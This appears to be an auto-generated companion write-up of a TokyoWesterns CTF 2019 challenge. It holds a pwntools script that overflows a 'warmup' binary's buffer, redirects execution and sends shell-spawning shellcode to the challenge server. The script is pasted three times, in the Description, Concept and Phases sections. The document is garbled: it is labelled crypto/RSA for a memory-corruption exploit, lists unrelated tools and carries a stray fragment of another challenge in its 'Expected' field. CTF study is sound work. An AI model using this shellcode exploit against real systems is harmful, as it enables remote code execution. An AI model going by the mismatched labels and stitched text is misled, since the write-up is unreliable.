# TokyoWesterns CTF 5th 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0A6DED812CC58368`
> Repository: balsn/ctf_writeup
> Original path: 20190831-tokyowesternsctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190831-tokyowesternsctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20190831 Tokyowesternsctf
**Difficulty:** 

## Description

from pwn import * context.arch = "amd64" r = process("./warmup") r = remote("nothing.chal.ctf.westerns.tokyo", 10001) r.sendlineafter(":)","A".ljust(0x100,"\x00")+p64(0x00601b00)+p64(0x4006db)+p64(0x601a00)*10) r.sendline(asm(shellcraft.sh()).ljust(0x108,"\x00")+p64(0x601a00)) r.interactive()

## Concept

from pwn import * context.arch = "amd64" r = process("./warmup") r = remote("nothing.chal.ctf.westerns.tokyo", 10001) r.sendlineafter(":)","A".ljust(0x100,"\x00")+p64(0x00601b00)+p64(0x4006db)+p64(0x601a00)*10) r.sendline(asm(shellcraft.sh()).ljust(0x108,"\x00")+p64(0x601a00)) r.interactive()

## Objective

Reproduce the documented solution for TokyoWesterns CTF 5th 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nothing more to say

## Tools

python, pwntools, gdb, file, john, git, pycryptodome, z3, sage

## Phases

### analysis: nothing more to say

from pwn import * context.arch = "amd64" r = process("./warmup") r = remote("nothing.chal.ctf.westerns.tokyo", 10001) r.sendlineafter(":)","A".ljust(0x100,"\x00")+p64(0x00601b00)+p64(0x4006db)+p64(0x601a00)*10) r.sendline(asm(shellcraft.sh()).ljust(0x108,"\x00")+p64(0x601a00)) r.interactive()

**Expected:** ### SecureKarte

Probability...

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190831-tokyowesternsctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190831-tokyowesternsctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
